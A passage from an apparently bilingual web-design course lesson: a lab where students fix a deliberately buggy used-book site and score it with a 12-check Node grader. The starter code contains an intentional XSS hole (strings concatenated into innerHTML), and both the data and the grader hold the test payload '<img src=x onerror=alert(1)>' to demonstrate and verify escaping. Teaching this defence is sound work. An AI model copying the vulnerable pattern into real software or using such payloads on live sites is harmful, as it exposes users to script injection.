  <span class="lc-body"><span class="lc-title">react.dev — Thinking in React</span><span class="lc-sub">Tài liệu chính thức: cách nhìn một giao diện và tách nó thành thành phần. Đọc sau khi xong mục 4 bài này.</span></span>
</a>
<a class="link-card" href="https://www.coursera.org/learn/javascript" target="_blank" rel="noopener">
  <span class="lc-ico">🎓</span>
  <span class="lc-body"><span class="lc-title">Coursera — Interactivity with JavaScript</span><span class="lc-sub">MOOC 3 của chuyên đề Web Design for Everybody: phần nền (mảng, vòng lặp, form) mà bài này xây tiếp lên.</span></span>
</a>
</div>
`,
    },
    {
      title: "A.6 — 🧪 Advanced Lab + 🛠 Project milestone (upgrade your project)|||A.6 — 🧪 Lab nâng cao + 🛠 Mốc dự án (nâng cấp dự án)",
      slug: "wed201c-d7-6-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Nhận một site cũ đầy lỗi, đo bằng bộ chấm 12 phép kiểm, sửa 4 nhóm (render, CSS hiện đại, SEO, module + fetch) rồi nâng cấp dự án của bạn.",
      content: `
<div class="ml-en">
<span class="eyebrow">WED201c · Advanced · Lesson A.6 · 🧪 Advanced Lab + 🛠 Project milestone (upgrade your project)</span>
<h2>Take over a buggy old site, measure every fault with a machine, fix it until the grader shows 12/12 — then use the same routine to upgrade your own project</h2>
<p class="lead">Lessons A.2–A.5 taught the pieces one by one: how the browser paints a page, modern CSS, SEO and speed, modules plus fetch. This lesson joins all four into ONE real job: you inherit a site somebody else abandoned (just like your first day of an OJT — on-the-job training — placement), measure its faults with a machine, fix them group by group, and measure again. When the lab is done you carry the same routine over to upgrade your own running project in the 🛠 Project milestone.</p>

<h3>Where this lesson sits in the course (and why it is worth doing)</h3>
<div class="callout ok"><p><strong>This part goes beyond the Coursera syllabus.</strong> No module teaches exactly this; the closest are MOOC 4 – Module 4 "Experiment!" (testing and checking; session 9) and MOOC 5 – Capstone, the validation – peer review – revise – submit modules (session 12). The TE and PE exams still revolve around Chapters 1–5, so this lab is NOT exam knowledge. It trains what the 120-minute PE and real jobs both need: <strong>take over code that is not yours, find faults by measuring instead of guessing, fix one group at a time and measure again</strong>.</p></div>
<p>You will reuse the four lessons you just finished, so every group of faults below names the lesson to revisit. This lab has the same "voice" as <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-6-lab">Lab 4</a> (rescuing a page that breaks on phones): take old code → measure → fix → measure again. The difference is that this time the faults live in four layers: the rendering path, CSS, SEO and JavaScript.</p>

<h3>Scenario: you inherit a site a student left half-finished</h3>
<p>A senior student built "Hoà Lạc Used-Book Market" — where students post their old textbooks for sale — then left for an internship, leaving a code folder and a list of complaints (a ticket — a bug report, something you will receive daily at a company). You take over. The list:</p>
<table><thead><tr><th>Users say</th><th>What you see</th><th>Group</th></tr></thead><tbody>
<tr><td>"The book list is completely empty when I open the page."</td><td>The Console (the browser's error panel) shows a red line; the script tag sits at the top of the page without defer</td><td>A</td></tr>
<tr><td>"The 'New' line slides jerkily; when the banner finishes loading the text jumps down."</td><td>the animation changes <code>left</code>; the banner image has no width/height and is marked lazy</td><td>A</td></tr>
<tr><td>"At night the page is blinding and the grey text is hard to read."</td><td>hard-coded colours all over the CSS, no dark mode, low contrast</td><td>B</td></tr>
<tr><td>"Pasting the link into Zalo/Facebook shows only the word 'Home' and no picture."</td><td>a generic title, no description, no Open Graph tags</td><td>C</td></tr>
<tr><td>"Google cannot tell what this page is about."</td><td>two h1 tags, a "click here" link, an empty alt, no canonical/robots/sitemap</td><td>C</td></tr>
<tr><td>"Someone gave a book a weird name and then the page ran a command."</td><td>code that concatenates strings into innerHTML; the data sits hard-coded in one JS file full of globals</td><td>D</td></tr>
</tbody></table>
<div class="note-ct"><strong>How it works at a company:</strong> you do not "fix everything in one sweep". Each group of faults is a commit (one recorded change in Git) with a clear message and before/after numbers; the whole series becomes a pull request (a request to merge code) that someone else reviews. This lab practises exactly that rhythm: measure → fix ONE group → measure again → commit.</div>
<p><strong>Brief:</strong> fix the site until the grader <code>03-kiem.mjs</code> gives <strong>12/12</strong>. You may edit any file in the site folder; you may NOT edit the grader. Then write the fix log and do the Project milestone at the end of the lesson.</p>

<h3>The map: four groups of faults A–D, each one a lesson of this chapter</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">Group A — the rendering path (lesson A.2)</div><div class="lz-nsub">A script blocks the parser (the part of the browser that reads HTML); an animation changes properties that trigger layout (layout = the step that measures every box); images do not reserve space so the page jumps (CLS).</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">Group B — modern CSS (lesson A.3)</div><div class="lz-nsub">Hard-coded colours repeated everywhere → CSS variables (custom properties); add a dark mode; check the contrast ratio with a formula, not with your eyes.</div></div></div>
<div class="lz-node"><span class="lz-badge">C</span><div class="lz-nbody"><div class="lz-ntitle">Group C — SEO and sharing (lesson A.4)</div><div class="lz-nsub">title/description, one h1, meaningful link text and alt, canonical, Open Graph, robots.txt, sitemap.xml.</div></div></div>
<div class="lz-node"><span class="lz-badge">D</span><div class="lz-nbody"><div class="lz-ntitle">Group D — modules, fetch, components (lesson A.5)</div><div class="lz-nsub">Split the code into module files; move data to a JSON file fetched with fetch; write a function that draws one book and escapes HTML characters to stop XSS (XSS = an attacker injecting code into your page).</div></div></div>
</div>
<p>The grader has 12 checks, each printing one <code>ĐẠT</code> (pass) or <code>LỖI</code> (fail) line:</p>
<table><thead><tr><th>Code</th><th>Lesson</th><th>Check</th></tr></thead><tbody>
<tr><td>A1</td><td>A.2</td><td>every <code>&lt;script src&gt;</code> has <code>defer</code> or <code>type="module"</code></td></tr>
<tr><td>A2</td><td>A.2</td><td><code>@keyframes</code> does not change left/top/width/height/margin</td></tr>
<tr><td>A3</td><td>A.2</td><td>every <code>&lt;img&gt;</code> has width + height; the first image is not lazy</td></tr>
<tr><td>B1</td><td>A.3</td><td>colours go through CSS variables; no hex code outside the variable declarations</td></tr>
<tr><td>B2</td><td>A.3</td><td>has <code>color-scheme</code> and <code>@media (prefers-color-scheme: dark)</code></td></tr>
<tr><td>B3</td><td>A.3</td><td>text contrast ≥ 4.5:1 in both light and dark mode (3 colour pairs)</td></tr>
<tr><td>C1</td><td>A.4</td><td><code>lang</code> + a specific title (10–60 characters) + a description (70–160 characters)</td></tr>
<tr><td>C2</td><td>A.4</td><td>exactly one h1; meaningful link text; every image has a non-empty alt</td></tr>
<tr><td>C3</td><td>A.4</td><td>canonical + 4 Open Graph tags + robots.txt + sitemap.xml</td></tr>
<tr><td>D1</td><td>A.5</td><td><code>main.js</code> loaded as a module, uses <code>import</code>, no <code>var</code> left</td></tr>
<tr><td>D2</td><td>A.5</td><td>data in <code>data/sach.json</code>; <code>main.js</code> uses <code>fetch</code> and checks <code>res.ok</code></td></tr>
<tr><td>D3</td><td>A.5</td><td>the grader REALLY RUNS your <code>renderSach</code> and <code>dinhDangGia</code></td></tr>
</tbody></table>
<p><strong>An everyday comparison:</strong> it is like seeing a doctor — measure first, treat one illness at a time, then come back for a check-up. Take four medicines at once and, if you get better, you cannot tell which one worked; if you get worse, you cannot tell which one caused it.</p>
<p>The routine for the whole lab — also the one you use at a company:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Measure</span><span class="lz-d">Run the grader or open DevTools; write the number down, do not guess.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Find the cause</span><span class="lz-d">Which line does the Console blame? Which CSS rule wins? What does the FAIL line say is missing?</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix ONE group</span><span class="lz-d">One group, one edit, one commit — so when a new fault appears you know where it came from.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Measure again</span><span class="lz-d">Go to the next group only when the score rose and no group dropped.</span></div>
</div>

<h3>Step 0 — Prepare the folder and the tools</h3>
<p>You need <strong>VS Code</strong>, <strong>Google Chrome</strong> and <strong>Node.js</strong> (type <code>node -v</code> in the Terminal; version 18 or newer works; this lesson was run for real on Node 26). Create a folder <code>lab-nang-cao</code> as in the tree below, then copy each file from the code blocks (the file name is written right above each block). Save every file as <strong>UTF-8</strong> so Vietnamese letters do not break.</p>
<pre><code class="language-text">lab-nang-cao/
  lib.mjs               (contrast-ratio function)
  03-kiem.mjs           (the GRADER, 12 checks — do not edit)
  04-serve.mjs          (tiny server to run modules and fetch)
  05-thu-may-chu.mjs    (tries the server)
  06-tuong-phan.mjs     (prints contrast ratios of colour pairs)
  06a-thu-mau.mjs       (tries ONE colour pair — used right away in group B)
  07-render-demo.mjs    (compares two ways of drawing the list)
  01-khoi-dau/          (YOU EDIT HERE: the old, buggy site)
    index.html
    css/style.css
    js/app.js
    img/banner.svg
  02-loi-giai/          (the solution: open only when you are done)</code></pre>
<div class="callout warn"><p>Create only <code>01-khoi-dau</code> right now. <code>02-loi-giai</code> comes at the end of the lesson; files 04, 05, 06 and 07 are for observing the solution, so copy them when you reach that part (only <code>06a-thu-mau.mjs</code> is used right away, in group B). Do not open the solution early: what you are training is how to FIND faults, not the answer.</p></div>
<p>The first file is the contrast-ratio function (used by the grader and by the colour exercise):</p>
<pre><code class="language-javascript"><span class="tok-comment">// lib.mjs — two small shared functions: hex colour to luminance, and the WCAG contrast ratio.</span>
<span class="tok-comment">// WCAG formula: L = 0.2126 R + 0.7152 G + 0.0722 B (after linearising each channel);</span>
<span class="tok-comment">// ratio = (lighter L + 0.05) / (darker L + 0.05). Normal text needs &gt;= 4.5 (level AA).</span>
export function doSang(hex) {
  const n = parseInt(hex.slice(1), 16);
  const [r, g, b] = [(n &gt;&gt; 16) &amp; 255, (n &gt;&gt; 8) &amp; 255, n &amp; 255].map((v) =&gt; {
    v /= 255;
    return v &lt;= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4;
  });
  return 0.2126 * r + 0.7152 * g + 0.0722 * b;
}

export function tuongPhan(hexA, hexB) {
  const [sang, toi] = [doSang(hexA), doSang(hexB)].sort((x, y) =&gt; y - x);
  return (sang + 0.05) / (toi + 0.05);
}</code></pre>
<p>The second file is the <strong>grader</strong>. Read it like any ordinary code: each check is one call to <code>kiem(...)</code> — this is also how real audit tools (linters) work, only theirs are more sophisticated.</p>
<pre><code class="language-javascript"><span class="tok-comment">// 03-kiem.mjs — the grader for the advanced lab: 12 checks in 4 groups A–D (one group per lesson of Chapter 7).</span>
<span class="tok-comment">// Run:  node 03-kiem.mjs 01-khoi-dau      (or your own site folder)</span>
<span class="tok-comment">// A "small linter" that reads files with regex — enough for the lab, NOT a replacement for Lighthouse or the W3C Validator.</span>
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { tuongPhan } from './lib.mjs';

const goc = path.resolve(process.argv[2] ?? '.');
const doc = (f) =&gt; { try { return fs.readFileSync(path.join(goc, f), 'utf8'); } catch { return null; } };
const html = doc('index.html') ?? '';
const css = doc('css/style.css') ?? '';
let dat = 0, tong = 0;

function kiem(ma, ten, ok, chiTiet = '') {
  tong++; if (ok) dat++;
  console.log(&#96;&#36;{ok ? 'ĐẠT' : 'LỖI'} &#36;{ma} &#36;{ten}&#36;{chiTiet ? ' — ' + chiTiet : ''}&#96;);
}
function khoiBlock(text, tuKhoa) { <span class="tok-comment">// take the text inside the matching { } after every hit of tuKhoa</span>
  const kq = [];
  for (const m of text.matchAll(tuKhoa)) {
    let d = 1, i = m.index + m[0].length;
    const dau = i;
    while (i &lt; text.length &amp;&amp; d &gt; 0) { if (text[i] === '{') d++; else if (text[i] === '}') d--; i++; }
    kq.push(text.slice(dau, i - 1));
  }
  return kq;
}
function docBien(text) {
  const v = {};
  for (const m of text.matchAll(/--([&#92;w-]+)&#92;s*:&#92;s*(#[0-9a-f]{6})&#92;b/gi)) v[m[1]] = m[2];
  return v;
}

console.log(&#96;Chấm thư mục: &#36;{path.basename(goc)}&#96;);

console.log('== Nhóm A — đường render (bài A.2)');
const scripts = [...html.matchAll(/&lt;script&#92;b([^&gt;]*)&gt;/gi)].map((m) =&gt; m[1]).filter((a) =&gt; /&#92;bsrc=/.test(a));
const chan = scripts.filter((a) =&gt; !/&#92;bdefer&#92;b|type="module"/.test(a));
kiem('A1', 'mọi &lt;script src&gt; có defer hoặc type="module"', scripts.length &gt; 0 &amp;&amp; chan.length === 0, &#96;&#36;{chan.length}/&#36;{scripts.length} script chặn parser&#96;);
const keyframes = khoiBlock(css, /@keyframes&#92;s+[&#92;w-]+&#92;s*&#92;{/g).join('&#92;n');
const dungLayout = [...new Set([...keyframes.matchAll(/&#92;b(left|top|right|bottom|width|height|margin[&#92;w-]*)&#92;s*:/g)].map((m) =&gt; m[1]))];
kiem('A2', '@keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)', dungLayout.length === 0, dungLayout.length ? 'đang đổi: ' + dungLayout.join(', ') : '');
const imgs = html.match(/&lt;img&#92;b[^&gt;]*&gt;/gi) ?? [];
const thieuCo = imgs.filter((t) =&gt; !(/&#92;bwidth="/.test(t) &amp;&amp; /&#92;bheight="/.test(t))).length;
const lazyDau = imgs.length &gt; 0 &amp;&amp; /loading="lazy"/.test(imgs[0]);
kiem('A3', 'mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy', thieuCo === 0 &amp;&amp; !lazyDau, &#96;&#36;{thieuCo}/&#36;{imgs.length} ảnh thiếu kích thước; ảnh đầu lazy: &#36;{lazyDau ? 'có' : 'không'}&#96;);

console.log('== Nhóm B — CSS hiện đại (bài A.3)');
const hexNgoai = css.split('&#92;n').filter((l) =&gt; /#[0-9a-f]{3,8}&#92;b/i.test(l) &amp;&amp; !/^&#92;s*--[&#92;w-]+&#92;s*:/.test(l)).length;
const soVar = (css.match(/var&#92;(--/g) ?? []).length;
kiem('B1', 'màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến)', hexNgoai === 0 &amp;&amp; soVar &gt;= 6, &#96;&#36;{hexNgoai} dòng còn hex trần, &#36;{soVar} lần dùng var(--…)&#96;);
kiem('B2', 'có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)', /color-scheme:&#92;s*light dark/.test(css) &amp;&amp; /@media&#92;s*&#92;(prefers-color-scheme:&#92;s*dark&#92;)/.test(css));
const viTriToi = css.search(/@media&#92;s*&#92;(prefers-color-scheme:&#92;s*dark&#92;)/);
const sang = docBien(viTriToi &lt; 0 ? css : css.slice(0, viTriToi));
const toi = { ...sang, ...(viTriToi &lt; 0 ? {} : docBien(css.slice(viTriToi))) };
const capMau = [['chu', 'nen'], ['link', 'nen'], ['chu-nhan', 'nhan']];
let thapNhat = Infinity, thieuBien = false;
for (const che of [sang, toi]) for (const [a, b] of capMau) {
  if (!che[a] || !che[b]) { thieuBien = true; continue; }
  thapNhat = Math.min(thapNhat, tuongPhan(che[a], che[b]));
}
kiem('B3', 'tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu)', !thieuBien &amp;&amp; thapNhat &gt;= 4.5, thieuBien ? 'thiếu biến --chu/--nen/--link/--chu-nhan/--nhan' : &#96;cặp thấp nhất &#36;{thapNhat.toFixed(2)}:1&#96;);

console.log('== Nhóm C — SEO và chia sẻ (bài A.4)');
const title = (html.match(/&lt;title&gt;([&#92;s&#92;S]*?)&lt;&#92;/title&gt;/i) ?? [])[1]?.trim() ?? '';
const mota = (html.match(/&lt;meta[^&gt;]*name="description"[^&gt;]*content="([^"]*)"/i) ?? [])[1] ?? '';
const chungChung = ['trang chủ', 'home', 'untitled', 'document'].includes(title.toLowerCase());
const okLang = /&lt;html[^&gt;]*&#92;blang="[a-z-]+"/i.test(html);
kiem('C1', 'lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự)', okLang &amp;&amp; !chungChung &amp;&amp; title.length &gt;= 10 &amp;&amp; title.length &lt;= 60 &amp;&amp; mota.length &gt;= 70 &amp;&amp; mota.length &lt;= 160,
  &#96;lang &#36;{okLang ? 'có' : 'thiếu'}, title &#36;{title.length} ký tự, description &#36;{mota.length} ký tự&#96;);
const h1 = (html.match(/&lt;h1[&#92;s&gt;]/gi) ?? []).length;
const chuLienKet = [...html.matchAll(/&lt;a&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/a&gt;/gi)].map((m) =&gt; m[1].trim().toLowerCase());
const xau = chuLienKet.filter((t) =&gt; ['bấm vào đây', 'click here', 'xem thêm', 'tại đây'].includes(t));
const altRong = imgs.filter((t) =&gt; !/&#92;balt="[^"]+"/.test(t)).length;
kiem('C2', 'đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng', h1 === 1 &amp;&amp; xau.length === 0 &amp;&amp; altRong === 0, &#96;&#36;{h1} h1, &#36;{xau.length} liên kết chữ xấu, &#36;{altRong} ảnh thiếu alt&#96;);
const og = ['og:title', 'og:type', 'og:url', 'og:image'].filter((p) =&gt; !html.includes(&#96;property="&#36;{p}"&#96;));
const ogAnhTuyetDoi = /property="og:image"&#92;s+content="https?:&#92;/&#92;//.test(html);
const robots = doc('robots.txt') ?? '', sitemap = doc('sitemap.xml') ?? '';
const okCanon = /&lt;link[^&gt;]*rel="canonical"[^&gt;]*href="https?:&#92;/&#92;//.test(html);
const okRobots = /User-agent:/i.test(robots) &amp;&amp; /^Sitemap:&#92;s*https?:&#92;/&#92;//im.test(robots);
const okSitemap = /&lt;urlset[&#92;s&gt;]/.test(sitemap) &amp;&amp; /&lt;loc&gt;https?:&#92;/&#92;//.test(sitemap);
kiem('C3', 'canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml', okCanon &amp;&amp; og.length === 0 &amp;&amp; ogAnhTuyetDoi &amp;&amp; okRobots &amp;&amp; okSitemap,
  &#96;canonical &#36;{okCanon ? 'có' : 'thiếu'}; OG thiếu: &#36;{og.length ? og.join(',') : 'không'}; robots &#36;{okRobots ? 'ổn' : 'thiếu/sai'}; sitemap &#36;{okSitemap ? 'ổn' : 'thiếu/sai'}&#96;);

console.log('== Nhóm D — module, fetch, thành phần (bài A.5)');
const main = doc('js/main.js') ?? '';
const jsTep = fs.existsSync(path.join(goc, 'js')) ? fs.readdirSync(path.join(goc, 'js')).filter((f) =&gt; f.endsWith('.js')) : [];
const coVar = jsTep.filter((f) =&gt; /&#92;bvar&#92;s/.test(doc('js/' + f)));
const okModule = /&lt;script[^&gt;]*type="module"[^&gt;]*src="js&#92;/main&#92;.js"/.test(html) &amp;&amp; /^&#92;s*import&#92;s/m.test(main);
kiem('D1', 'main.js nạp bằng type="module", có import, không còn var', okModule &amp;&amp; coVar.length === 0, &#96;module &#36;{okModule ? 'ổn' : 'thiếu'}; tệp còn var: &#36;{coVar.join(', ') || 'không'}&#96;);
let mang = null;
try { mang = JSON.parse(doc('data/sach.json')); } catch { /* để mang = null */ }
const okDuLieu = Array.isArray(mang) &amp;&amp; mang.length &gt; 0 &amp;&amp; mang.every((s) =&gt; typeof s.ten === 'string' &amp;&amp; typeof s.gia === 'number' &amp;&amp; typeof s.nguoiBan === 'string');
kiem('D2', 'dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok', okDuLieu &amp;&amp; /&#92;bfetch&#92;(/.test(main) &amp;&amp; /&#92;.ok&#92;b/.test(main), &#96;json &#36;{okDuLieu ? 'hợp lệ' : 'thiếu/sai'}; fetch &#36;{/&#92;bfetch&#92;(/.test(main) ? 'có' : 'không'}; .ok &#36;{/&#92;.ok&#92;b/.test(main) ? 'có' : 'không'}&#96;);
let chiTietD3 = '';
let okD3 = false;
try {
  const { renderSach } = await import(pathToFileURL(path.join(goc, 'js/sach-card.js')).href);
  const { dinhDangGia } = await import(pathToFileURL(path.join(goc, 'js/format.js')).href);
  const kq = renderSach({ ten: '&lt;img src=x onerror=alert(1)&gt;', gia: 45000, nguoiBan: 'A' });
  const sach = !kq.includes('&lt;img') &amp;&amp; kq.includes('&amp;lt;img');
  const gia = dinhDangGia(45000) === '45.000 ₫';
  okD3 = sach &amp;&amp; gia;
  chiTietD3 = &#96;tên độc được thoát: &#36;{sach ? 'có' : 'KHÔNG'}; dinhDangGia(45000) = "&#36;{dinhDangGia(45000)}"&#96;;
} catch (e) { chiTietD3 = 'không chạy được js/sach-card.js hoặc js/format.js (' + e.code + ')'; }
kiem('D3', 'renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫"', okD3, chiTietD3);

console.log(&#96;Điểm: &#36;{dat}/&#36;{tong}&#96;);</code></pre>
<div class="callout ok"><p>The grader is a "small linter" that reads files with regex (regular expressions — patterns for finding text) — enough for the lab, <strong>not a replacement</strong> for Lighthouse or the W3C Validator. It also uses a nice trick: check D3 does not read your code, it <strong>runs it for real</strong> (<code>import</code> then call the functions) and looks at the result.</p></div>
<p>Now create the starter site — four files, copied verbatim, faults included (the faults ARE the exercise):</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html&gt;
&lt;head&gt;
&lt;meta charset="utf-8"&gt;
&lt;title&gt;Trang chủ&lt;/title&gt;
&lt;link rel="stylesheet" href="css/style.css"&gt;
&lt;script src="js/app.js"&gt;&lt;/script&gt;
&lt;/head&gt;
&lt;body&gt;
&lt;header&gt;
  &lt;h1&gt;Chợ sách cũ Hoà Lạc&lt;/h1&gt;
  &lt;h1&gt;Sách giáo trình sinh viên&lt;/h1&gt;
&lt;/header&gt;
&lt;main&gt;
  &lt;img src="img/banner.svg" alt="" loading="lazy"&gt;
  &lt;p class="moi"&gt;Mới: đăng sách miễn phí. &lt;a href="#ds"&gt;bấm vào đây&lt;/a&gt;&lt;/p&gt;
  &lt;h2&gt;Sách đang có&lt;/h2&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
&lt;/main&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-css">body { font-family: sans-serif; background: #ffffff; color: #888888; margin: 0; }
header { background: #3b6fd8; color: #aac4f5; padding: 16px; }
a { color: #6b9bff; }
main { max-width: 720px; margin: 0 auto; padding: 16px; }
ul { list-style: none; padding: 0; display: grid; gap: 12px; }
li { background: #f3f4f6; padding: 12px; border: 1px solid #d1d5db; }
.moi { position: relative; animation: truot 2s infinite alternate; }
@keyframes truot {
  from { left: 0; }
  to { left: 40px; }
}</code></pre>
<pre><code class="language-javascript">var sach = [
  { ten: 'Nhập môn lập trình web', gia: 45000, nguoiBan: 'Minh' },
  { ten: 'Cấu trúc dữ liệu &amp; giải thuật', gia: 60000, nguoiBan: 'Lan' },
  { ten: '&lt;img src=x onerror=alert(1)&gt;', gia: 1000, nguoiBan: 'Kẻ lạ' }
];

function ve() {
  var html = '';
  for (var i = 0; i &lt; sach.length; i++) {
    html += '&lt;li&gt;' + sach[i].ten + ' — ' + sach[i].gia + 'đ — ' + sach[i].nguoiBan + '&lt;/li&gt;';
  }
  document.getElementById('ds').innerHTML = html;
}
ve();</code></pre>
<p>The banner is a very simple SVG file (a vector image — drawn from formulas, it does not blur when enlarged). Save it as <code>img/banner.svg</code>:</p>
<pre><code class="language-html">&lt;svg xmlns="http://www.w3.org/2000/svg" width="1200" height="400" viewBox="0 0 1200 400"&gt;&lt;rect width="1200" height="400" fill="#dbeafe"/&gt;&lt;rect x="150" y="120" width="120" height="180" fill="#1d4ed8"/&gt;&lt;rect x="290" y="100" width="120" height="200" fill="#f59e0b"/&gt;&lt;rect x="430" y="140" width="120" height="160" fill="#16a34a"/&gt;&lt;rect x="570" y="110" width="120" height="190" fill="#dc2626"/&gt;&lt;rect x="100" y="300" width="800" height="16" fill="#92400e"/&gt;&lt;/svg&gt;</code></pre>

<h3>Run the grader for the first time: the starting score is 0/12</h3>
<p>Stand in the <code>lab-nang-cao</code> folder and type:</p>
<pre><code class="language-bash">node 03-kiem.mjs 01-khoi-dau</code></pre>
<p>Result (a real run):</p>
<div class="out">Chấm thư mục: 01-khoi-dau
== Nhóm A — đường render (bài A.2)
LỖI A1 mọi &lt;script src&gt; có defer hoặc type="module" — 1/1 script chặn parser
LỖI A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin) — đang đổi: left
LỖI A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 1/1 ảnh thiếu kích thước; ảnh đầu lazy: có
== Nhóm B — CSS hiện đại (bài A.3)
LỖI B1 màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến) — 4 dòng còn hex trần, 0 lần dùng var(--…)
LỖI B2 có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)
LỖI B3 tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu) — thiếu biến --chu/--nen/--link/--chu-nhan/--nhan
== Nhóm C — SEO và chia sẻ (bài A.4)
LỖI C1 lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự) — lang thiếu, title 9 ký tự, description 0 ký tự
LỖI C2 đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng — 2 h1, 1 liên kết chữ xấu, 1 ảnh thiếu alt
LỖI C3 canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml — canonical thiếu; OG thiếu: og:title,og:type,og:url,og:image; robots thiếu/sai; sitemap thiếu/sai
== Nhóm D — module, fetch, thành phần (bài A.5)
LỖI D1 main.js nạp bằng type="module", có import, không còn var — module thiếu; tệp còn var: app.js
LỖI D2 dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok — json thiếu/sai; fetch không; .ok không
LỖI D3 renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫" — không chạy được js/sach-card.js hoặc js/format.js (ERR_MODULE_NOT_FOUND)
Điểm: 0/12</div>
<p>Read the result as a diagnosis: every <code>LỖI</code> line carries detail (<code>1/1 script chặn parser</code>, <code>4 dòng còn hex trần</code>, <code>title 9 ký tự</code>…) telling you what to fix. The D3 line reports <code>ERR_MODULE_NOT_FOUND</code>, meaning Node looked for the file <code>js/sach-card.js</code> and it does not exist — correct, you have not written it yet.</p>

<h3>See it with your own eyes before fixing: what the broken page looks like</h3>
<ol>
<li>Open <code>01-khoi-dau/index.html</code> in Chrome (double-click the file, or use Live Server in VS Code). The book list is <strong>empty</strong>.</li>
<li>Press <strong>F12</strong> (Mac: Cmd+Option+I) to open DevTools (the developer tools), tab <strong>Console</strong>. You see a red line containing <code>TypeError: Cannot set properties of null (setting 'innerHTML')</code>. It means: <code>document.getElementById('ds')</code> returned <code>null</code> — because the script tag sits inside <code>&lt;head&gt;</code> and runs the INSTANT the browser reaches it, when the <code>&lt;ul id="ds"&gt;</code> tag does not exist yet. This is the "script blocks the parser" of lesson A.2 in flesh and blood.</li>
<li>Try a quick fix: change <code>&lt;script src="js/app.js"&gt;</code> to <code>&lt;script defer src="js/app.js"&gt;</code>, save, reload. The list appears — and <strong>a dialog saying "1" pops up</strong>. That is the third book, named <code>&lt;img src=x onerror=alert(1)&gt;</code>: the code that glues strings into <code>innerHTML</code> turned the book name into a broken image tag, and the browser ran <code>onerror</code>. The dialog is harmless only because the example chose <code>alert</code>; a real attacker does not use <code>alert</code> — they read cookies, rewrite the page, or redirect you to a scam page.</li>
<li>Tab <strong>Elements</strong>: right-click the line <code>Mới: đăng sách miễn phí</code> → look at the <code>animation</code> rule; tab <strong>Network</strong>: find <code>banner.svg</code> — an above-the-fold image carrying <code>loading="lazy"</code> is in the wrong place; in group A you will remove it.</li>
</ol>
<div class="callout danger"><p><strong>Attacker's corner — XSS is real.</strong> In 2005 the Samy worm spread across MySpace using only JavaScript planted in user profiles, and it spread extremely fast — because the site displayed content written by other people without blocking code. The defence you will build yourself in group D: <strong>data is always text</strong> — escape the characters <code>&lt; &gt; &amp; " '</code> before putting them into HTML, or use <code>textContent</code>. Revisit <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">3.7 — DOM API</a> and <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a>.</p></div>

<h3>Requirements: do the groups in order A → B → C → D</h3>
<p>After EACH group: run <code>node 03-kiem.mjs 01-khoi-dau</code>, write the score in your log, commit. See the table of checks above to know where the score should rise.</p>
<h4>Group A — the rendering path (revisit <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>; animation: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">2.9</a>; images: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">4.3</a>)</h4>
<ol>
<li><strong>A1.</strong> Make the script tag stop blocking the parser (<code>defer</code>). In group D you will change it to <code>type="module"</code>; a module is deferred by default, just like defer.</li>
<li><strong>A2.</strong> Rewrite <code>@keyframes truot</code> to use <code>transform</code> instead of <code>left</code> (changing <code>left</code> forces the browser to re-measure layout every frame; <code>transform</code> usually needs only the compositing step). Add <code>@media (prefers-reduced-motion: reduce)</code> that turns the animation off for people prone to dizziness (the grader does not check it, but it is the right professional habit).</li>
<li><strong>A3.</strong> Banner: add <code>width="1200" height="400"</code> (the browser computes the ratio in advance and reserves the space before the image finishes loading, so text does not jump — less CLS, Cumulative Layout Shift) and remove <code>loading="lazy"</code> from the first image (the biggest image is often the LCP candidate — Largest Contentful Paint, the moment the main content appears; lazy-loading it slows it down). Add <code>img { max-width: 100%; height: auto; }</code> so the image still shrinks with the screen.</li>
</ol>
<h4>Group B — modern CSS (revisit <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-3-css-hien-dai">A.3</a>)</h4>
<ol>
